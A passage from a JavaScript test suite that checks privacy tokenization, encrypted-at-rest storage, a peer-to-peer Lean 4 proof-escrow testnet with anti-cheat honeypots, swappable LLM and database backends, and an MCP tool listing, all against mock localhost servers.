      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  return s.finish();
}

async function runP2pTestnetAndGraphBoltSuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);
  const P2pTestnet = require(path.join(PROJECT_DIR, 'p2p_testnet.js'));
  const P2pWorker = require(path.join(PROJECT_DIR, 'p2p_worker.js'));
  const leanRunner = require(path.join(PROJECT_DIR, 'lean_runner.js'));

  const validLean = [
    'theorem p2p_sample_add (a b : Nat) : a + b = b + a := by',
    '  exact Nat.add_comm a b'
  ].join('\n');
  const validLeanAlt = [
    'theorem p2p_sample_zero (n : Nat) : n + 0 = n := by',
    '  exact Nat.add_zero n'
  ].join('\n');
  const validLeanRev = [
    'theorem p2p_sample_mul (a b : Nat) : a * b = b * a := by',
    '  exact Nat.mul_comm a b'
  ].join('\n');
  const sorryLean = [
    'theorem p2p_bad_sorry (a b : Nat) : a + b = b + a := by',
    '  sorry'
  ].join('\n');

  await s.runCheck('Pure-JS HMAC-SHA256 & Graph-Bolt referential integrity', () => {
    const k = 'local-secret-salt-for-qa';
    const m = 'ENTITY|broker apex';
    const expectedHmac = crypto.createHmac('sha256', k).update(m).digest('hex');
    assert.strictEqual(Engine.hmacSha256Hex(k, m), expectedHmac, 'Pure-JS hmacSha256Hex diverged from Node crypto');

    const expectedSha = crypto.createHash('sha256').update('hello 🚀 $1,450').digest('hex');
    assert.strictEqual(Engine.sha256Hex('hello 🚀 $1,450'), expectedSha, 'Pure-JS sha256Hex diverged from Node crypto');

    const missingSaltErr = Engine.tokenizeTextGraphBolt('Broker Apex rate $1,450', { salt: '' });
    assert.strictEqual(missingSaltErr.ok, false);
    assert.strictEqual(missingSaltErr.code, Engine.ERROR_CODES.ERR_TOKENIZER_SALT_REQUIRED);

    const state = Engine.createInitialConsoleState();
    const proj = Engine.create_project(state, { id: 'proj-gb', title: 'GraphBolt QA', reason: 'Test vaultless tokenization.' });
    const created = Engine.create_fractal_room(state, {
      id: 'room-gb-1',
      project_id: 'proj-gb',
      parent_room_id: proj.active_room_id,
      title: 'Broker Apex - dispatch contract',
      subject: 'Broker Apex rate $1,450 contact alice@broker.example',
      body: 'Confirm Broker Apex pays $1,450 to alice@broker.example at 123 Main Street.',
      reason: 'Preserve privacy before P2P broadcast.'
    });
    assert.strictEqual(created.ok, true);
    const room = state.rooms['room-gb-1'];
    room.ste_spec = 'INPUT broker : Bool\nOUTPUT ok : Bool\nRULE r1: WHEN broker = true THEN ok = true\nDEFAULT ok = false';
    room.rules.push({
      id: 'rule-gb',
      directive: 'Never leak Broker Apex rate $1,450 or alice@broker.example.',
      reason: 'Client privacy.',
      status: 'active'
    });
    room.logic_contract = {
      if_inputs: ['Broker Apex confirmed $1,450'],
      do_action: 'Notify alice@broker.example',
      then_outputs: ['Dispatch accepted for Broker Apex at $1,450'],
      limitations: [],
      unbound_ifs: [],
      allowed_side_effects: []
    };

    const tokRes = Engine.tokenizeRoomPayloadForNetwork(room, { salt: k, custom_terms: ['Main Street'] });
    assert.strictEqual(tokRes.ok, true, tokRes.error);
    assert.strictEqual(tokRes.tokenized, true);
    const wire = JSON.stringify(tokRes.payload);
    assert.ok(!wire.includes('Broker Apex'), 'Raw entity leaked');
    assert.ok(!wire.includes('$1,450'), 'Raw currency leaked');
    assert.ok(!wire.includes('alice@broker.example'), 'Raw email leaked');
    assert.ok(!wire.includes(k), 'Raw salt leaked');
    assert.ok(tokRes.payload.ste_spec.includes('INPUT') && tokRes.payload.ste_spec.includes('RULE') && tokRes.payload.ste_spec.includes('THEN'), 'STE keywords must stay untouched');

    // Verify deterministic referential integrity across fields
    const apexTok = tokRes.forward_map['Broker Apex'];
    assert.ok(apexTok && tokRes.payload.title.includes(apexTok) && tokRes.payload.body.includes(apexTok) && tokRes.payload.logic_contract.if_inputs[0].includes(apexTok), 'Referential integrity failed across fields');

    const unlocked = Engine.detokenizeNetworkResult(tokRes.payload, tokRes.reverse_map);
    assert.strictEqual(unlocked.body, room.body);
    assert.strictEqual(unlocked.title, room.title);
    assert.strictEqual(unlocked.logic_contract.do_action, room.logic_contract.do_action);
    return `hmac parity ok + ${tokRes.detections_count} tokens round-tripped cleanly`;
  });

  await s.runCheck('Room visibility & optional Presidio HTTP sidecar adapter', async () => {
    const state = Engine.createInitialConsoleState();
    const proj = Engine.create_project(state, { id: 'proj-vis', title: 'Visibility QA', reason: 'Test visibility flag.' });
    const created = Engine.create_fractal_room(state, {
      id: 'room-vis-1',
      project_id: 'proj-vis',
      parent_room_id: proj.active_room_id,
      title: 'Private Room',
      reason: 'Default private.'
    });
    assert.strictEqual(created.room.visibility, 'PRIVATE_TOKENIZED');
    assert.ok(created.room.yaml_spec.includes('visibility: "PRIVATE_TOKENIZED"') || created.room.yaml_spec.includes('visibility: PRIVATE_TOKENIZED'));

    const badVis = Engine.set_room_visibility(state, 'room-vis-1', 'WORLD_RAW');
    assert.strictEqual(badVis.ok, false);
    assert.strictEqual(badVis.code, Engine.ERROR_CODES.ERR_VISIBILITY_INVALID);

    const tState = P2pTestnet.createInitialTestnetState();
    const privPub = await P2pTestnet.publishVerifiedPublicRoom(tState, {
      visibility: 'PRIVATE_TOKENIZED',
      title: 'Should Block',
      lean_code: validLean
    }, { runRealLean4Verify: leanRunner.runRealLean4Verify });
    assert.strictEqual(privPub.ok, false);
    assert.strictEqual(privPub.code, Engine.ERROR_CODES.ERR_VISIBILITY_INVALID);

    const okVis = Engine.set_room_visibility(state, 'room-vis-1', 'PUBLIC_SHARED', 'tester');
    assert.strictEqual(okVis.ok, true);
    assert.strictEqual(state.rooms['room-vis-1'].visibility, 'PUBLIC_SHARED');

    // Mock Microsoft Presidio HTTP /analyze sidecar
    const sample = 'Coordinate with ProjectNebula secret partner.';
    const startIdx = sample.indexOf('ProjectNebula');
    const mockSrv = http.createServer((req, res) => {
      if (req.method === 'POST' && req.url === '/analyze') {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify([{ start: startIdx, end: startIdx + 'ProjectNebula'.length, entity_type: 'ORG', score: 0.99 }]));
        return;
      }
      res.writeHead(404);
      res.end();
    });
    await new Promise(resolve => mockSrv.listen(0, '127.0.0.1', resolve));
    const port = mockSrv.address().port;
    try {
      const pRes = await P2pTestnet.detectEntitiesWithOptionalPresidio(sample, `http://127.0.0.1:${port}`);
      assert.strictEqual(pRes.ok, true);
      assert.strictEqual(pRes.used, true);
      assert.strictEqual(pRes.entities[0].text, 'ProjectNebula');

      const tok = Engine.tokenizeTextGraphBolt(sample, { salt: 'qa-salt', extra_entities: pRes.entities });
      assert.strictEqual(tok.ok, true);
      assert.ok(!tok.tokenized_text.includes('ProjectNebula'));
      assert.strictEqual(Engine.detokenizeTextGraphBolt(tok.tokenized_text, tok.reverse_map), sample);
    } finally {
      await new Promise(resolve => mockSrv.close(resolve));
    }

    // Graceful fallback when Presidio is offline
    const offRes = await P2pTestnet.detectEntitiesWithOptionalPresidio('hi', `http://127.0.0.1:${port}`);
    assert.strictEqual(offRes.fallback, true);
    assert.deepStrictEqual(offRes.entities, []);
    return 'default PRIVATE_TOKENIZED + Presidio sidecar merge & offline fallback ok';
  });

  await s.runCheck('Phase 1 anti-cheat Test Credits, real Lean 4 escrow & honeypots', async () => {
    const tState = P2pTestnet.createInitialTestnetState();
    assert.strictEqual(P2pTestnet.registerPeer(tState, { peer_id: 'alice', ai_provider: 'gemini-mcp', allocates_compute: false }).ok, true);
    assert.strictEqual(P2pTestnet.registerPeer(tState, { peer_id: 'bob', ai_provider: 'qwen-local', allocates_compute: true }).ok, true);
    assert.strictEqual(P2pTestnet.registerPeer(tState, { peer_id: 'dave', ai_provider: 'lean4-cpu-validator', allocates_compute: true }).ok, true);
    // Re-registering alice must not double-mint starter credits
    P2pTestnet.registerPeer(tState, { peer_id: 'alice', display_name: 'Alice Updated' });
    assert.strictEqual(tState.total_faucet_minted, 300);

    const tooRich = P2pTestnet.postProofJob(tState, {
      requester_id: 'alice', visibility: 'PUBLIC_SHARED', room_title: 'Too Expensive', bounty_credits: 500
    });
    assert.strictEqual(tooRich.code, Engine.ERROR_CODES.ERR_P2P_INSUFFICIENT_CREDITS);

    const unleakedBlock = P2pTestnet.postProofJob(tState, {
      requester_id: 'alice', visibility: 'PRIVATE_TOKENIZED', tokenized: false, room_title: 'Raw Private', bounty_credits: 10
    });
    assert.strictEqual(unleakedBlock.code, Engine.ERROR_CODES.ERR_TOKENIZER_LEAK_DETECTED);

    const posted = P2pTestnet.postProofJob(tState, {
      requester_id: 'alice', visibility: 'PUBLIC_SHARED', room_title: 'Commutativity Contract', bounty_credits: 10, lean_code: validLean
    });
    assert.strictEqual(posted.ok, true);
    assert.strictEqual(posted.requester_credits, 90);
    assert.strictEqual(posted.requester_escrow_locked, 10);

    const selfSub = P2pTestnet.submitJobSolution(tState, { job_id: posted.job.job_id, miner_id: 'alice', lean_code: validLean });
    assert.strictEqual(selfSub.code, Engine.ERROR_CODES.ERR_P2P_SELF_SETTLEMENT);

    const badSub = P2pTestnet.submitJobSolution(tState, { job_id: posted.job.job_id, miner_id: 'bob', lean_code: sorryLean });
    assert.strictEqual(badSub.ok, true);
    const badVal = await P2pTestnet.validateAndSettleJob(tState, {
      job_id: posted.job.job_id, submission_id: badSub.submission.submission_id, validator_id: 'dave'
    }, { runRealLean4Verify: leanRunner.runRealLean4Verify });
    assert.strictEqual(badVal.ok, false);
    assert.strictEqual(badVal.code, Engine.ERROR_CODES.ERR_LEAN_SORRY_DETECTED);
    assert.strictEqual(tState.peers.bob.credits, 100);

    const goodSub = P2pTestnet.submitJobSolution(tState, { job_id: posted.job.job_id, miner_id: 'bob', lean_code: validLean });
    const selfVal = await P2pTestnet.validateAndSettleJob(tState, {
      job_id: posted.job.job_id, submission_id: goodSub.submission.submission_id, validator_id: 'bob'
    }, { runRealLean4Verify: leanRunner.runRealLean4Verify });
    assert.strictEqual(selfVal.code, Engine.ERROR_CODES.ERR_P2P_SELF_SETTLEMENT);

    const settled = await P2pTestnet.validateAndSettleJob(tState, {
      job_id: posted.job.job_id, submission_id: goodSub.submission.submission_id, validator_id: 'dave'
    }, { runRealLean4Verify: leanRunner.runRealLean4Verify });
    assert.strictEqual(settled.ok, true, settled.error);
    assert.strictEqual(settled.miner_payout, 8);
    assert.strictEqual(settled.validator_payout, 2);
    assert.strictEqual(tState.peers.alice.credits, 90);
    assert.strictEqual(tState.peers.alice.escrow_locked, 0);
    assert.strictEqual(tState.peers.bob.credits, 108);
    assert.strictEqual(tState.peers.dave.credits, 102);
    assert.strictEqual(settled.conservation.ok, true);

    const dup = P2pTestnet.postProofJob(tState, {
      requester_id: 'alice', visibility: 'PUBLIC_SHARED', room_title: 'Commutativity Contract', bounty_credits: 10, lean_code: validLean
    });
    assert.strictEqual(dup.code, Engine.ERROR_CODES.ERR_P2P_DUPLICATE_JOB);

    const hp = P2pTestnet.createHoneypotChallenge(tState, { kind: 'broken_sorry' });
    const honest = P2pTestnet.submitHoneypotVerdict(tState, { honeypot_id: hp.honeypot_id, validator_id: 'dave', claimed_valid: false });
    assert.strictEqual(honest.ok, true);
    const lazy = P2pTestnet.submitHoneypotVerdict(tState, { honeypot_id: hp.honeypot_id, validator_id: 'bob', claimed_valid: true });
    assert.strictEqual(lazy.ok, false);
    assert.strictEqual(lazy.code, Engine.ERROR_CODES.ERR_P2P_HONEYPOT_FAILED);
    assert.strictEqual(tState.peers.bob.reputation.trust_score, 75);
    assert.strictEqual(P2pTestnet.auditLedgerConservation(tState).ok, true);
    return '8/2 escrow split + real Lean 4 + dedup + honeypot slash + hash-chain conservation ok';
  });

  await s.runCheck('BYO-AI Shared Verified Graph & CONTRADICTS/SUPERSEDES lineage', async () => {
    const tState = P2pTestnet.createInitialTestnetState();
    P2pTestnet.registerPeer(tState, { peer_id: 'alice', ai_provider: 'gemini-mcp', allocates_compute: false });
    P2pTestnet.registerPeer(tState, { peer_id: 'carol', ai_provider: 'claude-mcp', allocates_compute: false });

    const p1 = await P2pTestnet.publishVerifiedPublicRoom(tState, {
      author_peer_id: 'alice',
      ai_provider: 'gemini-mcp',
      visibility: 'PUBLIC_SHARED',
      title: 'Shared Arithmetic Rule v1',
      subject: 'Zero identity law',
      lean_code: validLeanAlt,
      tags: ['math', 'identity']
    }, { runRealLean4Verify: leanRunner.runRealLean4Verify });
    assert.strictEqual(p1.ok, true, p1.error);
    assert.ok(p1.cid.startsWith('penny-cid-'));

    const p2 = await P2pTestnet.publishVerifiedPublicRoom(tState, {
      author_peer_id: 'carol',
      ai_provider: 'claude-mcp',
      visibility: 'PUBLIC_SHARED',
      title: 'Shared Arithmetic Rule v2',
      subject: 'Commutativity revision',
      lean_code: validLeanRev,
      edges: [{ type: 'SUPERSEDES', target_cid: p1.cid, reason: 'Expanded rule.' }]
    }, { runRealLean4Verify: leanRunner.runRealLean4Verify });
    assert.strictEqual(p2.ok, true, p2.error);

    const p3 = await P2pTestnet.publishVerifiedPublicRoom(tState, {
      author_peer_id: 'alice',
      ai_provider: 'gemini-mcp',
      visibility: 'PUBLIC_SHARED',
      title: 'Alternative Arithmetic Branch',
      subject: 'Competing commutativity framing',
      lean_code: validLean,
      edges: [{ type: 'CONTRADICTS', target_cid: p2.cid, reason: 'Different framing.' }]
    }, { runRealLean4Verify: leanRunner.runRealLean4Verify });
    assert.strictEqual(p3.ok, true, p3.error);

    const defQ = P2pTestnet.querySharedGraph(tState, {});
    assert.strictEqual(defQ.total, 2, 'Superseded node should be hidden by default');
    const allQ = P2pTestnet.querySharedGraph(tState, { include_superseded: true });
    assert.strictEqual(allQ.total, 3);
    assert.strictEqual(tState.shared_graph[p1.cid].superseded_by, p2.cid);
    assert.ok(tState.shared_graph[p2.cid].contradicted_by.includes(p3.cid));
    return `zero-compute BYO-AI graph ok (${p1.cid.slice(0, 18)} -> ${p2.cid.slice(0, 18)})`;
  });

  await s.runCheck('Isolated HTTP server + p2p_worker.js + 49-tool MCP stdio check', async () => {
    const testPort = await getFreePort();
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-qa-p2p-'));
    const stateFile = path.join(tmpDir, 'exocortex_console.json');
    const p2pFile = path.join(tmpDir, 'exocortex_p2p_testnet.json');
    const saltFile = path.join(tmpDir, '.graph_bolt_salt');
    const srvProc = spawn(process.execPath, [path.join(PROJECT_DIR, 'server.js')], {
      env: Object.assign({}, process.env, {
        PORT: String(testPort),
        PENNY_DATA_DIR: tmpDir,
        PENNY_STATE_FILE: stateFile,
        PENNY_P2P_STATE_FILE: p2pFile,
        PENNY_GRAPH_BOLT_SALT_FILE: saltFile,
        PENNY_AUTH_DISABLED: '1',
        PENNY_DISABLE_CLOUD_WORKER: '1',
        PENNY_DISABLE_TUNNEL: '1'
      }),
      windowsHide: true,
      stdio: ['ignore', 'pipe', 'pipe']
    });
    const baseUrl = `http://127.0.0.1:${testPort}`;
    try {
      await waitForServerReady(baseUrl);
      const tokResp = await httpRequestJson(`${baseUrl}/api/tokenizer/preview`, 'POST', {
        text: 'Broker Apex offered $1,450 via alice@broker.example'
      });
      assert.strictEqual(tokResp.status, 200);
      assert.strictEqual(tokResp.json.ok, true);
      assert.strictEqual(tokResp.json.roundtrip_exact, true);
      assert.ok(!tokResp.json.tokenized_text.includes('Broker Apex'));

      await httpRequestJson(`${baseUrl}/api/p2p/peers/register`, 'POST', { peer_id: 'alice', ai_provider: 'gemini-mcp', allocates_compute: false });
      await httpRequestJson(`${baseUrl}/api/p2p/peers/register`, 'POST', { peer_id: 'bob', ai_provider: 'ollama-qwen', allocates_compute: true });
      const jobResp = await httpRequestJson(`${baseUrl}/api/p2p/jobs`, 'POST', {
        requester_id: 'alice', visibility: 'PUBLIC_SHARED', room_title: 'HTTP Worker Proof', bounty_credits: 10, lean_code: validLean
      });
      assert.strictEqual(jobResp.json.ok, true);
      const subResp = await httpRequestJson(`${baseUrl}/api/p2p/jobs/submit`, 'POST', {
        job_id: jobResp.json.job.job_id, miner_id: 'bob', lean_code: validLean
      });
      assert.strictEqual(subResp.json.ok, true);

      const workerPass = await P2pWorker.runOneValidationPass({
        coordinator: baseUrl, peerId: 'dave-cpu', mode: 'validator', computeSharePct: 40, token: ''
      });
      assert.strictEqual(workerPass.ok, true);
      assert.strictEqual(workerPass.settled, 1);

      const pubResp = await httpRequestJson(`${baseUrl}/api/p2p/graph/publish`, 'POST', {
        author_peer_id: 'alice', visibility: 'PUBLIC_SHARED', title: 'HTTP Public Rule', lean_code: validLeanAlt
      });
      assert.strictEqual(pubResp.json.ok, true);
      const graphResp = await httpRequestJson(`${baseUrl}/api/p2p/graph`, 'GET');
      assert.ok(graphResp.json.total >= 2);

      // Verify MCP stdio exposes 49 tools including Graph-Bolt/P2P + chat history + search + relatedness tools
      const reqs = [
        JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2024-11-05' } }),
        JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/list', params: {} }),
        JSON.stringify({ jsonrpc: '2.0', id: 3, method: 'tools/call', params: { name: 'penny_p2p_status', arguments: {} } }),
        JSON.stringify({ jsonrpc: '2.0', id: 4, method: 'tools/call', params: { name: 'penny_tokenize_room', arguments: { text: 'Broker Zenith rate $2,000' } } })
      ].join('\n') + '\n';
      const mcpRes = spawnSync(process.execPath, [path.join(PROJECT_DIR, 'penny-mcp', 'server.js')], {
        input: reqs,
        encoding: 'utf8',
        timeout: 10000,
        windowsHide: true,
        env: Object.assign({}, process.env, {
          PENNY_DATA_DIR: tmpDir,
          PENNY_STATE_FILE: stateFile,
          PENNY_P2P_STATE_FILE: p2pFile,
          PENNY_GRAPH_BOLT_SALT_FILE: saltFile
        })
      });
      assert.strictEqual(mcpRes.status, 0, mcpRes.stderr);
      const lines = String(mcpRes.stdout || '').trim().split(/\r?\n/).filter(Boolean).map(l => JSON.parse(l));
      const toolsList = lines.find(m => m.id === 2).result.tools;
      const names = new Set(toolsList.map(t => t.name));
      assert.strictEqual(toolsList.length, 50, `Expected 50 MCP tools, got ${toolsList.length}`);
      ['penny_tokenize_room', 'penny_p2p_status', 'penny_p2p_submit_job', 'penny_p2p_publish_public', 'penny_p2p_query_graph', 'penny_pull_chat_history', 'penny_search_rooms', 'penny_get_related_rooms', 'penny_investigate'].forEach(n => {
        assert.ok(names.has(n), `Missing MCP tool ${n}`);
      });
      const stJson = JSON.parse(lines.find(m => m.id === 3).result.content[0].text);
      assert.strictEqual(stJson.conservation.ok, true);
      const tkJson = JSON.parse(lines.find(m => m.id === 4).result.content[0].text);
      assert.strictEqual(tkJson.roundtrip_exact, true);
      assert.ok(!tkJson.tokenized_text.includes('Broker Zenith'));
      return `HTTP + p2p_worker settled 1 job + ${toolsList.length} MCP tools ok`;
    } finally {
      try { srvProc.kill(); } catch (_) {}
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  return s.finish();
}

async function runSwappableStorageAndLlmSuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);
  const StorageAdapter = require(path.join(PROJECT_DIR, 'storage_adapter.js'));
  const LlmProvider = require(path.join(PROJECT_DIR, 'llm_provider.js'));

  function makeSamplePrivateState() {
    const state = Engine.createInitialConsoleState();
    const proj = Engine.create_project(state, { id: 'proj-vault', title: 'Vault QA', reason: 'Test tokenized storage.' });
    const created = Engine.create_fractal_room(state, {
      id: 'room-vault-priv',
      project_id: 'proj-vault',
      parent_room_id: proj.active_room_id,
      title: 'Broker Apex Load Contract',
      subject: 'Broker Apex pays $1,450',
      body: 'Confirm Broker Apex rate $1,450 via dispatch@apexfreight.example phone 555-234-5678.',
      reason: 'Private client load.'
    });
    created.room.visibility = 'PRIVATE_TOKENIZED';
    const pub = Engine.create_fractal_room(state, {
      id: 'room-vault-pub',
      project_id: 'proj-vault',
      parent_room_id: proj.active_room_id,
      title: 'Public Math Rule',
      body: 'Public addition commutativity note.',
      reason: 'Publicly shared.'
    });
    pub.room.visibility = 'PUBLIC_SHARED';
    Engine.appendMessage(state, { role: 'user', text: 'Email dispatch@apexfreight.example for Broker Apex $1,450.', room_id: 'room-vault-priv' });
    return state;
  }

  await s.runCheck('Tokenized-at-rest Local JSON & AES-256-GCM vault round-trip', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-qa-json-'));
    try {
      const salt = 'qa-account-salt-999999999999';
      const filePath = path.join(tmpDir, 'state.json');
      const adapter = StorageAdapter.createStorageAdapter({
        backend: 'local_json',
        filePath,
        tokenizeAtRest: true,
        accountSalt: salt
      });
      const sample = makeSamplePrivateState();
      const saveRes = await adapter.saveState(sample);
      assert.strictEqual(saveRes.ok, true, saveRes.error);
      const rawText = fs.readFileSync(filePath, 'utf8');
      for (const secret of ['Broker Apex', '$1,450', 'dispatch@apexfreight.example', '555-234-5678', salt]) {
        assert.ok(!rawText.includes(secret), `Raw leak in JSON file: ${secret}`);
      }
      assert.ok(rawText.includes('Public Math Rule'), 'PUBLIC_SHARED room should remain readable');

      const lockedRes = await adapter.loadState({ accountSalt: '' });
      assert.strictEqual(lockedRes.ok, true);
      assert.strictEqual(lockedRes.locked, true);
      assert.ok(!lockedRes.state.rooms['room-vault-priv'].body.includes('Broker Apex'));

      const wrongRes = await adapter.loadState({ accountSalt: 'wrong-salt' });
      assert.strictEqual(wrongRes.ok, false);
      assert.strictEqual(wrongRes.code, Engine.ERROR_CODES.ERR_STORAGE_VAULT_DECRYPT_FAIL);

      const unlocked = await adapter.loadState({ accountSalt: salt });
      assert.strictEqual(unlocked.ok, true);
      assert.strictEqual(unlocked.locked, false);
      assert.strictEqual(unlocked.state.rooms['room-vault-priv'].body, sample.rooms['room-vault-priv'].body);
      assert.strictEqual(unlocked.state.messages[0].text, sample.messages[0].text);
      return `vault ok (${saveRes.stats.vault_entries} entries, wrong salt blocked)`;
    } finally {
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  await s.runCheck('Swappable SQLite (node:sqlite) & mock Firebase RTDB tokenized-at-rest', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-qa-sqlite-'));
    let mockFb = null;
    try {
      const salt = 'qa-sqlite-salt-888888888888';
      const sqlitePath = path.join(tmpDir, 'penny.sqlite');
      const sqliteAdapter = StorageAdapter.createStorageAdapter({
        backend: 'sqlite',
        sqlitePath,
        tokenizeAtRest: true,
        accountSalt: salt
      });
      const sample = makeSamplePrivateState();
      const sSave = await sqliteAdapter.saveState(sample);
      assert.strictEqual(sSave.ok, true, sSave.error);

      const rawBytes = fs.readFileSync(sqlitePath).toString('latin1');
      for (const secret of ['Broker Apex', '$1,450', 'dispatch@apexfreight.example', '555-234-5678', salt]) {
        assert.ok(!rawBytes.includes(secret), `Raw leak in SQLite file: ${secret}`);
      }
      const { DatabaseSync } = require('node:sqlite');
      const db = new DatabaseSync(sqlitePath);
      const rows = db.prepare('SELECT room_id, visibility, title FROM rooms_index').all();
      db.close();
      const privRow = rows.find(r => r.room_id === 'room-vault-priv');
      const pubRow = rows.find(r => r.room_id === 'room-vault-pub');
      assert.ok(privRow && !privRow.title.includes('Broker Apex'), 'SQLite rooms_index leaked private title');
      assert.ok(pubRow && pubRow.title === 'Public Math Rule', 'SQLite rooms_index should keep public title');

      const sLoad = await sqliteAdapter.loadState({ accountSalt: salt });
      assert.strictEqual(sLoad.ok, true);
      assert.strictEqual(sLoad.state.rooms['room-vault-priv'].body, sample.rooms['room-vault-priv'].body);

      // Mock Firebase RTDB PUT/GET
      let storedCloudJson = '';
      mockFb = http.createServer((req, res) => {
        if (req.method === 'PUT') {
          let b = '';
          req.on('data', c => { b += c.toString('utf8'); });
          req.on('end', () => {
            storedCloudJson = b;
            res.writeHead(200, { 'Content-Type': 'application/json' });
            res.end(b);
          });
          return;
        }
        if (req.method === 'GET') {
          res.writeHead(200, { 'Content-Type': 'application/json' });
          res.end(storedCloudJson || 'null');
          return;
        }
        res.writeHead(404);
        res.end();
      });
      await new Promise(resolve => mockFb.listen(0, '127.0.0.1', resolve));
      const fbPort = mockFb.address().port;
      const fbAdapter = StorageAdapter.createStorageAdapter({
        backend: 'firebase_rtdb',
        firebaseDbUrl: `http://127.0.0.1:${fbPort}`,
        tokenizeAtRest: true,
        accountSalt: salt
      });
      const fbSave = await fbAdapter.saveState(sample);
      assert.strictEqual(fbSave.ok, true, fbSave.error);
      assert.ok(!storedCloudJson.includes('Broker Apex') && !storedCloudJson.includes('dispatch@apexfreight.example'));
      const fbLoad = await fbAdapter.loadState({ accountSalt: salt });
      assert.strictEqual(fbLoad.ok, true);
      assert.strictEqual(fbLoad.state.rooms['room-vault-priv'].body, sample.rooms['room-vault-priv'].body);
      assert.throws(() => StorageAdapter.createStorageAdapter({ backend: 'unknown_db' }));
      return 'sqlite + mock firebase_rtdb tokenized-at-rest ok';
    } finally {
      if (mockFb) await new Promise(resolve => mockFb.close(resolve));
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  await s.runCheck('Swappable LLM provider (OpenAI-compatible & Ollama) + Graph-Bolt outbound scrub', async () => {
    const bad = await LlmProvider.callSwappableLlm({ provider: 'bogus_llm', prompt: 'hi' });
    assert.strictEqual(bad.ok, false);
    assert.strictEqual(bad.code, Engine.ERROR_CODES.ERR_LLM_PROVIDER_UNSUPPORTED);

    let receivedOpenAi = '';
    const mockOpenAi = http.createServer((req, res) => {
      let b = '';
      req.on('data', c => { b += c.toString('utf8'); });
      req.on('end', () => {
        receivedOpenAi = b;
        const p = JSON.parse(b || '{}');
        const userTxt = (p.messages || []).find(m => m.role === 'user')?.content || '';
        const eTok = userTxt.match(/ENTITY_ALPHA_[0-9A-F]{6}/)?.[0] || 'ENT';
        const rTok = userTxt.match(/VAL_USD_[0-9A-F]{6}/)?.[0] || 'RATE';
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ choices: [{ message: { content: JSON.stringify({ reply: `Checked ${eTok} at ${rTok}` }) } }] }));
      });
    });
    let receivedOllamaAuth = '';
    const mockOllama = http.createServer((req, res) => {
      receivedOllamaAuth = req.headers.authorization || '';
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ message: { content: JSON.stringify({ reply: 'Local Ollama verified ok.' }) } }));
    });
    await new Promise(resolve => mockOpenAi.listen(0, '127.0.0.1', resolve));
    await new Promise(resolve => mockOllama.listen(0, '127.0.0.1', resolve));
    try {
      const oaiRes = await LlmProvider.callSwappableLlm({
        provider: 'openai_compatible',
        baseUrl: `http://127.0.0.1:${mockOpenAi.address().port}/v1`,
        model: 'gpt-4o-mini',
        apiKey: 'mock-key',
        prompt: 'Check Broker Apex rate $1,450 via alice@broker.example',
        tokenizeBeforeLlm: true,
        accountSalt: 'qa-llm-salt-123456'
      });
      assert.strictEqual(oaiRes.ok, true, oaiRes.error);
      assert.strictEqual(oaiRes.tokenized_outbound, true);
      assert.ok(!receivedOpenAi.includes('Broker Apex') && !receivedOpenAi.includes('$1,450') && !receivedOpenAi.includes('alice@broker.example'));
      assert.ok(oaiRes.reply.includes('Broker Apex') && oaiRes.reply.includes('$1,450'));

      const olRes = await LlmProvider.callSwappableLlm({
        provider: 'ollama',
        baseUrl: `http://127.0.0.1:${mockOllama.address().port}`,
        model: 'qwen2.5:7b',
        prompt: 'offline local test',
        tokenizeBeforeLlm: false
      });
      assert.strictEqual(olRes.ok, true, olRes.error);
      assert.strictEqual(receivedOllamaAuth, '');
      assert.strictEqual(olRes.reply, 'Local Ollama verified ok.');
      return 'openai_compatible scrubbed + ollama zero-key ok';
    } finally {
      await new Promise(resolve => mockOpenAi.close(resolve));
      await new Promise(resolve => mockOllama.close(resolve));
    }
  });

  await s.runCheck('HTTP /api/llm/config, /api/storage/config, /api/storage/sync & console UI controls', async () => {
    const testPort = await getFreePort();
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-qa-cfg-'));
    const srvProc = spawn(process.execPath, [path.join(PROJECT_DIR, 'server.js')], {
      env: Object.assign({}, process.env, {
        PORT: String(testPort),
        PENNY_DATA_DIR: tmpDir,
        PENNY_STATE_FILE: path.join(tmpDir, 'exocortex_console.json'),
        PENNY_GRAPH_BOLT_SALT_FILE: path.join(tmpDir, '.graph_bolt_salt'),
        PENNY_AUTH_DISABLED: '1',
        PENNY_DISABLE_CLOUD_WORKER: '1',
        PENNY_DISABLE_TUNNEL: '1'
      }),
      windowsHide: true,
      stdio: ['ignore', 'pipe', 'pipe']
    });
    const baseUrl = `http://127.0.0.1:${testPort}`;
    try {
      await waitForServerReady(baseUrl);
      const llmSave = await httpRequestJson(`${baseUrl}/api/llm/config`, 'POST', {
        provider: 'openai_compatible', model: 'gpt-4o-mini', base_url: 'https://api.openai.com/v1/chat/completions', api_key: 'sk-secret-qa', tokenize_before_llm: true
      });
      assert.strictEqual(llmSave.status, 200);
      assert.strictEqual(llmSave.json.has_api_key, true);
      assert.strictEqual(llmSave.json.api_key, undefined, 'Raw api_key must never be echoed');

      const llmGet = await httpRequestJson(`${baseUrl}/api/llm/config`, 'GET');
      assert.strictEqual(llmGet.json.provider, 'openai_compatible');
      assert.strictEqual(llmGet.json.tokenize_before_llm, true);

      const stSave = await httpRequestJson(`${baseUrl}/api/storage/config`, 'POST', {
        backend: 'sqlite', sqlite_path: path.join(tmpDir, 'cfg.sqlite'), tokenize_at_rest: true
      });
      assert.strictEqual(stSave.status, 200);
      assert.strictEqual(stSave.json.backend, 'sqlite');
      assert.ok(stSave.json.salt_fingerprint && stSave.json.salt_fingerprint.length === 12);

